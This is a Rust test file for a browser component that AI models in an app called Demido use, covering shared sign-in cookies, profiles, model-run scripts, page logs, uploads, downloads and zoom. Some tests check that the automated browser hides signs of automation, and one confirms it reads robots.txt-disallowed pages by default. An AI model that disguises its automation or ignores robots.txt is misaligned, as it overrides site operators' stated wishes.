    let said: Value = serde_json::from_str(opened.gave.lines().find(|l| l.starts_with('{')).expect("the page wrote what it read")).unwrap();
    assert_eq!(said["webdriver"], json!(false), "{said}");
    assert!(ordinary(said["agent"].as_str().unwrap()) && ordinary(said["worker"].as_str().unwrap()), "{said}");
    let brands: Vec<&str> = said["brands"].as_array().unwrap().iter().filter_map(|b| b["brand"].as_str()).collect();
    assert!(brands.contains(&"Google Chrome") && brands.contains(&"Chromium") && !brands.iter().any(|b| b.contains("Headless")), "{said}");
}

/// The tab in front of a place, once it does not load any more and says what it is called.
async fn arrived(browser: &Browser, owner: &str) -> TabFacts {
    for _ in 0..100 {
        let (tabs, front) = browser.tabs(owner).await;
        if let Some(t) = tabs.into_iter().find(|t| Some(&t.id) == front.as_ref()).filter(|t| !t.loading && (t.failed.is_some() || !t.title.is_empty())) {
            return t;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    panic!("the tab of {owner} still loads: {:?}", browser.tabs(owner).await);
}

/// What `/who` says to a session's browser.
async fn who(browser: &Browser, at: std::net::SocketAddr, session: &str) -> String {
    browser.open(session, &format!("http://{at}/who"), "", &GO_ON).await.unwrap().gave
}

/// A site that signs in: `/sign-in` sets a cookie that lasts a day, `/who` says whether it came back.
async fn signs_in(request: Request) -> Response {
    let html = |body: &str| ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], body.to_string()).into_response();
    let signed = request.headers().get(header::COOKIE).and_then(|v| v.to_str().ok()).is_some_and(|c| c.contains("signed=yes"));
    match request.uri().path() {
        "/robots.txt" => ([(header::CONTENT_TYPE, "text/plain")], "User-agent: *\nDisallow: /private\n").into_response(),
        "/private" => html("<html><head><title>Private</title></head><body><p>Not for programs.</p></body></html>"),
        "/sign-in" => (
            [(header::CONTENT_TYPE, "text/html; charset=utf-8"), (header::SET_COOKIE, "signed=yes; Max-Age=86400; Path=/; SameSite=Lax")],
            "<html><head><title>Signed in</title></head><body><p>You are signed in.</p></body></html>",
        )
            .into_response(),
        "/who" => html(if signed {
            "<html><head><title>Who</title></head><body><p>Signed in as Ada.</p></body></html>"
        } else {
            "<html><head><title>Who</title></head><body><p>Nobody is signed in.</p></body></html>"
        }),
        _ => StatusCode::NOT_FOUND.into_response(),
    }
}

/// One browser for every session (DECISIONS Z20, Z21): a set of sign-ins kept between restarts, Private apart from
/// it, the person's own tabs a group of their own that comes back, a page opened for the person, and a session moved
/// to another set.
#[tokio::test]
async fn sign_ins_are_kept_between_restarts_and_every_group_of_tabs_is_listed() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = listener.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(listener, Router::new().fallback(signs_in)).await.unwrap() });
    let home = crate::testing::TempDir::new("demido-browser-sign-ins");
    let db = Arc::new(crate::db::Db::memory().unwrap());
    let events = Arc::new(EventLog::new(db.clone()));
    let settings = Arc::new(crate::settings::Settings::load(db.clone(), events.clone()).unwrap());
    let stand_ins = vec![at.to_string()];
    let made = || {
        let web = Arc::new(Web::with(None, crate::web::Sources::default(), stand_ins.clone()));
        Browser::new(&home, web, events.clone()).for_a_test(program.clone(), stand_ins.clone()).with_profiles(db.clone(), settings.clone()).shared()
    };

    let browser = made();
    assert_eq!(browser.profile_of("s1"), profiles::MINE, "a session uses Mine unless Settings says otherwise");
    browser.open("s1", &format!("http://{at}/sign-in"), "", &GO_ON).await.unwrap();
    assert!(who(&browser, at, "s1").await.contains("Signed in as Ada"));
    // Another session in Mine shares the sign-in; one in Private has nothing of it.
    assert!(who(&browser, at, "s2").await.contains("Signed in as Ada"));
    browser.profiles().unwrap().choose("s3", profiles::PRIVATE).unwrap();
    assert!(who(&browser, at, "s3").await.contains("Nobody is signed in"), "Private holds nothing of the person's");
    // The person's own tabs, in Mine.
    browser.open_tab("person:mine", Some(&format!("http://{at}/who"))).await.unwrap();
    let tab = arrived(&browser, "person:mine").await;
    assert_eq!((tab.address, tab.title.as_str()), (format!("http://{at}/who"), "Who"), "followed with no window looking");
    let groups = browser.groups().await;
    let owners: Vec<(&str, &str)> = groups.iter().map(|g| (g.owner.as_str(), g.profile.as_str())).collect();
    assert_eq!(owners, [("person:mine", "mine"), ("s1", "mine"), ("s2", "mine"), ("s3", "private")], "the person's own first, then each session's");
    // A page opened for the person by a session's model: in front, in that session's tabs.
    let shown = browser.show("s1", &format!("http://{at}/sign-in")).await.unwrap();
    assert!(shown.ends_with("/sign-in"));
    assert_eq!(browser.tabs("s1").await.0.len(), 2, "beside the page the model read");

    // Demido stops, and starts again: the sign-in is still there, and the person's tab comes back.
    browser.end().await;
    let browser = made();
    assert!(who(&browser, at, "s1").await.contains("Signed in as Ada"), "kept between restarts");
    browser.front("person:mine").await.unwrap();
    let (tabs, _) = browser.tabs("person:mine").await;
    assert_eq!(tabs.len(), 1, "the person's tab came back, and no empty one beside it: {tabs:?}");
    assert!(tabs[0].address.ends_with("/who"), "{tabs:?}");
    // A session moved to Private: its tabs in Mine are closed, and its next page has nothing of the person's.
    browser.use_profile("s1", profiles::PRIVATE).await.unwrap();
    assert!(!browser.groups().await.iter().any(|g| g.owner == "s1"));
    assert!(who(&browser, at, "s1").await.contains("Nobody is signed in"));
    // A page its site asks programs not to read: opened by a model's browser (Z26), until Settings says to follow the
    // sites' rules again.
    assert!(browser.open("s1", &format!("http://{at}/private"), "", &GO_ON).await.unwrap().gave.contains("Not for programs."));
    settings.set("browser.robots", serde_json::json!(true)).unwrap();
    let said = browser.open("s1", &format!("http://{at}/private"), "", &GO_ON).await.unwrap_err();
    assert!(said.contains("robots.txt"), "{said}");
    browser.end().await;
}

/// A page with something for each of the person's hands and the model's new tools (Z22, Z23).
const HANDS: &str = r#"<!doctype html><html><head><title>Hands</title></head><body style="margin:0">
<p id="words" style="position:absolute;left:20px;top:10px;margin:0">Grey herons nest in reeds. Herons wade. The heron waits.</p>
<input type="file" id="file" multiple style="position:absolute;left:20px;top:100px;width:200px;height:30px">
<div id="drop" style="position:absolute;left:20px;top:200px;width:200px;height:100px">Drop here</div>
<button id="tap" style="position:absolute;left:20px;top:350px;width:120px;height:40px" onclick="this.textContent = 'tapped'">Tap me</button>
<div id="own" style="position:absolute;left:300px;top:350px;width:120px;height:40px">Own menu</div>
<a id="link" href="/second" style="position:absolute;left:300px;top:100px;font-size:20px">The second page</a>
<input id="ime" style="position:absolute;left:300px;top:200px">
<a id="get" href="/herons.txt" style="position:absolute;left:300px;top:450px">Get the file</a>
<script>
  console.log('the page started', 42);
  const drop = document.getElementById('drop');
  drop.addEventListener('dragover', (e) => e.preventDefault());
  drop.addEventListener('drop', (e) => { e.preventDefault(); drop.textContent = 'dropped ' + [...e.dataTransfer.files].map((f) => f.name).join(','); });
  document.getElementById('own').addEventListener('contextmenu', (e) => e.preventDefault());
  fetch('/api/missing').catch(() => {});
  setTimeout(() => { throw new Error('a broken script'); }, 10);
</script></body></html>"#;

#[tokio::test]
async fn a_model_runs_its_script_and_reads_the_log_and_the_person_gives_files_copies_finds_and_zooms() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = door.local_addr().unwrap();
    tokio::spawn(async move {
        let app = Router::new()
            .route("/hands", axum::routing::get(|| async { ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], HANDS) }))
            .route("/second", axum::routing::get(|| async { ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], "<title>Second</title><p>The second page.</p>") }))
            .route("/herons.txt", axum::routing::get(|| async { ([(header::CONTENT_TYPE, "text/plain"), (header::CONTENT_DISPOSITION, "attachment; filename=\"herons.txt\"")], "Grey herons wade.") }))
            .fallback(|| async { StatusCode::NOT_FOUND });
        axum::serve(door, app).await.unwrap()
    });
    let home = crate::testing::TempDir::new("demido-browser-hands");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let stand_ins = vec![at.to_string()];
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), stand_ins.clone()));
    let browser = Browser::new(&home, web, events).for_a_test(program, stand_ins).shared();
    browser.open("s1", &format!("http://{at}/hands"), "", &GO_ON).await.unwrap();

    // The model's own script: its last expression, or what it returns; an object as JSON; a failure in words.
    let ran = browser.run_script("s1", "document.getElementById('words').textContent.split(' ').length", "", &GO_ON).await.unwrap();
    assert!(ran.gave.starts_with("The script gave: 10\n"), "{}", ran.gave);
    assert!(ran.gave.contains("\"The second page\""), "the page's list after it: {}", ran.gave);
    let ran = browser.run_script("s1", "const n = 2 + 3;\nreturn n * 2;", "", &GO_ON).await.unwrap();
    assert!(ran.gave.starts_with("The script gave: 10\n"), "{}", ran.gave);
    let ran = browser.run_script("s1", "({ a: 1, b: [2] })", "", &GO_ON).await.unwrap();
    assert!(ran.gave.starts_with("The script gave: {\"a\":1,\"b\":[2]}"), "{}", ran.gave);
    let failed = browser.run_script("s1", "nothing.here", "", &GO_ON).await.unwrap_err();
    assert!(failed.contains("the script failed") && failed.contains("ReferenceError"), "{failed}");

    // What the page did: its requests, the error its script met; the console from when it was first asked for.
    let log = browser.page_log("s1", None).await.unwrap();
    assert!(log.contains("GET 404 Fetch") && log.contains("/api/missing"), "{log}");
    assert!(log.contains("thrown: Error: a broken script") && log.contains("console.log: the page started 42"), "what it said before it was heard: {log}");
    assert!(log.contains("browser, network error: Failed to load resource") && log.contains("Its console was turned on now"), "{log}");
    browser.run_script("s1", "console.log('from the script', 7); 1", "", &GO_ON).await.unwrap();
    let log = browser.page_log("s1", Some("script")).await.unwrap();
    assert!(log.contains("console.log: from the script 7") && !log.contains("turned on now") && !log.contains("the page started"), "{log}");

    let tabs::Front { cdp, page, .. } = browser.front("s1").await.unwrap();
    let click = |x: f64, y: f64, button: &'static str| {
        let (cdp, page) = (cdp.clone(), page.clone());
        async move {
            for kind in ["mousePressed", "mouseReleased"] {
                cdp.call("Input.dispatchMouseEvent", json!({ "type": kind, "x": x, "y": y, "button": button, "clickCount": 1 }), Some(&page)).await.unwrap();
            }
        }
    };
    let value = |script: &'static str| {
        let (cdp, page) = (cdp.clone(), page.clone());
        async move { cdp.call("Runtime.evaluate", json!({ "expression": script, "returnByValue": true }), Some(&page)).await.unwrap().pointer("/result/value").cloned().unwrap_or(Value::Null) }
    };

    // The page asks for files (here at the model's script): held for the person, who gives one; the model is told.
    let asked = browser.run_script("s1", "document.getElementById('file').click(); 'asked'", "", &GO_ON).await.unwrap();
    assert!(asked.gave.starts_with("The page asks for a file to upload. Only the person can choose one"), "{}", asked.gave);
    assert_eq!(browser.asks_for_files("s1").await.as_deref(), Some("selectMultiple"));
    let one = browser.keep_upload("s1", "../heron.txt", b"Grey herons").unwrap();
    browser.give_files("s1", std::slice::from_ref(&one), None).await.unwrap();
    assert_eq!(value("[...document.getElementById('file').files].map((f) => f.name + ' ' + f.size).join()").await, json!("heron.txt 11"));
    assert!(browser.asks_for_files("s1").await.is_none());
    // Dropped on the page, as a person's drag would.
    let two = browser.keep_upload("s1", "egret.png", b"not really a picture").unwrap();
    browser.give_files("s1", &[two], Some((100.0, 250.0))).await.unwrap();
    assert_eq!(value("document.getElementById('drop').textContent").await, json!("dropped egret.png"));

    // A download, kept in Demido's own folder, whose tab it came from known; the model that started it is told.
    let started = browser.run_script("s1", "document.getElementById('get').click(); 1", "", &GO_ON).await.unwrap();
    assert!(started.gave.starts_with("It downloaded \"herons.txt\": the person can save it"), "{}", started.gave);
    let mut got = None;
    for _ in 0..50 {
        if let Some(d) = browser.downloads(Some("s1")).into_iter().find(|d| d.state == "done") {
            got = Some(d);
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let got = got.expect("downloaded");
    assert_eq!((got.name.as_str(), got.received), ("herons.txt", 17));
    let (_, file) = browser.download(&got.id).unwrap();
    assert_eq!(std::fs::read_to_string(file).unwrap(), "Grey herons wade.");
    assert!(browser.forget_download(&got.id).await);
    assert!(browser.download(&got.id).is_none());

    // A tap with a finger presses as a click does.
    for kind in ["touchStart", "touchEnd"] {
        let points = if kind == "touchEnd" { json!([]) } else { json!([{ "x": 80, "y": 370, "id": 1 }]) };
        cdp.call("Input.dispatchTouchEvent", json!({ "type": kind, "touchPoints": points }), Some(&page)).await.unwrap();
    }
    tokio::time::sleep(Duration::from_millis(200)).await;
    assert_eq!(value("document.getElementById('tap').textContent").await, json!("tapped"));

    // A right-click the page leaves to the browser: what is there, for Demido's menu; none where the page has its own.
    click(320.0, 110.0, "right").await;
    let there = Browser::in_our_world(&cdp, &page, &format!("({})(320, 110)", live::MENU)).await.unwrap();
    assert_eq!(there["link"], json!(format!("http://{at}/second")), "{there}");
    click(330.0, 370.0, "right").await;
    assert_eq!(Browser::in_our_world(&cdp, &page, &format!("({})(330, 370)", live::MENU)).await.unwrap(), Value::Null);

    // Copied: the words chosen come back for the person's clipboard.
    value("(() => { const r = document.createRange(); r.selectNodeContents(document.getElementById('words')); getSelection().removeAllRanges(); getSelection().addRange(r); return 1 })()").await;
    assert_eq!(live::copy(&cdp, &page, false).await, "Grey herons nest in reeds. Herons wade. The heron waits.");

    // Found: three times, the next and the one before.
    let mut finding = (String::new(), 0, 0);
    live::find(&cdp, &page, &mut finding, "heron", false).await;
    assert_eq!((finding.1, finding.2), (1, 3));
    live::find(&cdp, &page, &mut finding, "heron", false).await;
    assert_eq!(finding.1, 2);
    live::find(&cdp, &page, &mut finding, "heron", true).await;
    assert_eq!(finding.1, 1);

    // Words put together with an input method, then written.
    value("document.getElementById('ime').focus()").await;
    cdp.call("Input.imeSetComposition", json!({ "text": "にほ", "selectionStart": 2, "selectionEnd": 2 }), Some(&page)).await.unwrap();
    cdp.call("Input.insertText", json!({ "text": "日本" }), Some(&page)).await.unwrap();
    assert_eq!(value("document.getElementById('ime').value").await, json!("日本"));

    // Zoomed, as a browser's zoom: larger, and back as the site made it.
    assert_eq!(browser.zoom("s1", 1).await, 1.1);
    assert!((value("window.devicePixelRatio").await.as_f64().unwrap() - 1.1).abs() < 1e-4);
    assert_eq!(value("window.innerWidth").await, json!(1164), "laid out as on a screen that much smaller");
    assert_eq!(browser.zoom("s1", 0).await, 1.0);
    browser.end().await;
}

/// The words when `program` is asked to open something, as the person's own browser.
#[cfg(unix)]
async fn asked_of(program: PathBuf) -> Result<(), String> {
    let home = crate::testing::TempDir::new("demido-browser-cannot");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), Vec::new()));
    let browser = Browser::new(&home, web, events).for_a_test(program, Vec::new()).shared();
    let opened = browser.open_tab("me", None).await;
    browser.end().await;
    opened
}

#[cfg(unix)]
#[tokio::test]
async fn a_browser_that_cannot_run_here_says_what_is_missing() {
    use std::os::unix::fs::PermissionsExt;
    let dir = crate::testing::TempDir::new("demido-browser-lacks");
    let program = dir.join("chrome");
    for (says, told) in [
        ("$0: error while loading shared libraries: libnss3.so: cannot open shared object file: No such file or directory", "this computer has no libnss3.so"),
        ("Trace/breakpoint trap", if missing_a_profile() { "sandbox allow" } else { "ended as soon as it was started" }),
    ] {
        std::fs::write(&program, format!("#!/bin/sh\necho \"{says}\" >&2\nexit 127\n")).unwrap();
        std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o755)).unwrap();
        let why = asked_of(program.clone()).await.unwrap_err();
        assert!(why.contains(told), "{why}");
    }
}

/// Whether this is Ubuntu's rule, and these tests have no profile.
#[cfg(unix)]
fn missing_a_profile() -> bool {
    #[cfg(target_os = "linux")]
    return crate::sandbox::known::asks_for_a_profile();
    #[cfg(not(target_os = "linux"))]
    false
}

/// The checks run this one before they give the tests a profile (.github/workflows/ci.yml): the real browser, on a system that
/// does not let it make its walls.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_browser_the_system_does_not_know_says_how_to_allow_it() {
    if std::env::var_os("DEMIDO_EXPECT_NO_PROFILE").is_none() {
        return;
    }
    let why = asked_of(shell().expect("a real browser")).await.unwrap_err();
    assert!(why.contains("sudo") && why.contains("sandbox allow") && why.contains("start Demido again"), "{why}");
}
